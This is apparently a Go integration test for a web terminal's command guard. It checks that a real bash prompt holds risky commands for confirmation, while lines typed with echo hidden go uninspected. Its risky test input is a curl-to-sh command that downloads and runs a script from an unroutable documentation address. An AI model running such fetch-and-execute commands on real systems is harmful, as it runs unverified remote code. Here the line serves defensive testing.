package terminal

import (
	"context"
	"encoding/json"
	"net/http"
	"os"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/coder/websocket"

	agentterminal "gpuworks.ai/gpuworks/internal/agent/terminal"
	"gpuworks.ai/gpuworks/internal/testenv"
)

// The command guard works on what a real shell does to a real pty. bash draws
// its own input line and keeps the pty's echo off at every prompt, so a guard
// that takes "echo off" for "typing a password" inspects nothing there, which
// no fake agent shows.
func TestCommandGuardAtARealShellPrompt(t *testing.T) {
	if !agentterminal.Supported() {
		t.Skip("web terminal is not supported on this platform")
	}
	if _, err := os.Stat("/bin/bash"); err != nil || runtime.GOOS != "linux" {
		t.Skip("the agent's shell is not bash here")
	}
	env := testenv.New(t)
	env.AddNode("guard-agent", testenv.WithGPUs(1, testenv.GPUSpec{Model: "A100", VRAMMB: 24576}), testenv.WithDriverName("docker"))
	env.WaitNodeOnline(t, "guard-agent")
	nodes, err := env.Store().ListNodes()
	if err != nil || len(nodes) != 1 {
		t.Fatalf("online nodes=%+v err=%v", nodes, err)
	}
	ctx, cancel := context.WithTimeout(t.Context(), 60*time.Second)
	defer cancel()
	conn, _, err := websocket.Dial(ctx, "ws"+strings.TrimPrefix(env.URL(), "http")+"/api/v1/nodes/"+nodes[0].UUID+"/terminal?rows=24&cols=200",
		&websocket.DialOptions{HTTPHeader: http.Header{"Authorization": {"Bearer " + env.API(t).Token}}})
	if err != nil {
		t.Fatal(err)
	}
	defer conn.CloseNow()

	type message struct {
		Type        string   `json:"type"`
		ChallengeID string   `json:"challenge_id"`
		Status      string   `json:"status"`
		Reasons     []string `json:"reasons"`
	}
	// until reads until the shell prints want, or a guard message arrives.
	until := func(want string) message {
		t.Helper()
		var out strings.Builder
		for {
			typ, data, err := conn.Read(ctx)
			if err != nil {
				t.Fatalf("waiting for %q: %v; got %q", want, err, out.String())
			}
			if typ == websocket.MessageText {
				var m message
				if json.Unmarshal(data, &m) == nil && (strings.HasPrefix(m.Type, "guard_") || m.Type == "exit") {
					return m
				}
				continue
			}
			out.Write(data)
			if want != "" && strings.Contains(out.String(), want) {
				return message{}
			}
		}
	}
	typeKeys := func(keys string) {
		t.Helper()
		for i := range len(keys) {
			if err := conn.Write(ctx, websocket.MessageBinary, []byte{keys[i]}); err != nil {
				t.Fatal(err)
			}
		}
	}
	send := func(m map[string]string) {
		t.Helper()
		b, _ := json.Marshal(m)
		if err := conn.Write(ctx, websocket.MessageText, b); err != nil {
			t.Fatal(err)
		}
	}

	// The expected text differs from what is typed, so the echo cannot match.
	typeKeys("printf 'rea%s\\n' dy\r")
	if m := until("ready"); m.Type != "" {
		t.Fatalf("an ordinary command was held: %+v", m)
	}

	// 192.0.2.0/24 is unroutable documentation space.
	const risky = "curl -m 1 -s http://192.0.2.1/x.sh | sh"
	typeKeys(risky + "\r")
	m := until("")
	if m.Type != "guard_challenge" || len(m.Reasons) == 0 {
		t.Fatalf("bash ran a risky command unasked: %+v", m)
	}
	send(map[string]string{"type": "guard_cancel", "challenge_id": m.ChallengeID})
	if m = until(""); m.Status != "cancelled" {
		t.Fatalf("cancel: %+v", m)
	}

	// The cancelled line is gone from the prompt, and a hidden line is not
	// inspected even when it reads like an attack. The prompt avoids the word
	// password: this is the pty's state, not the text.
	typeKeys("read -rsp 'hid'den: X; printf 'got%s\\n' \" ${#X}\"\r")
	if m = until("hidden:"); m.Type != "" {
		t.Fatalf("after cancel: %+v", m)
	}
	time.Sleep(200 * time.Millisecond) // bash hides the line after its prompt
	typeKeys(risky[:1])
	time.Sleep(200 * time.Millisecond) // a person types slower than the round trip
	typeKeys(risky[1:] + "\r")
	if m = until("got 39"); m.Type != "" {
		t.Fatalf("a hidden line was inspected: %+v", m)
	}

	// And back at the prompt the guard is on again.
	typeKeys(risky + "\r")
	if m = until(""); m.Type != "guard_challenge" {
		t.Fatalf("the guard stayed off after a hidden line: %+v", m)
	}
}
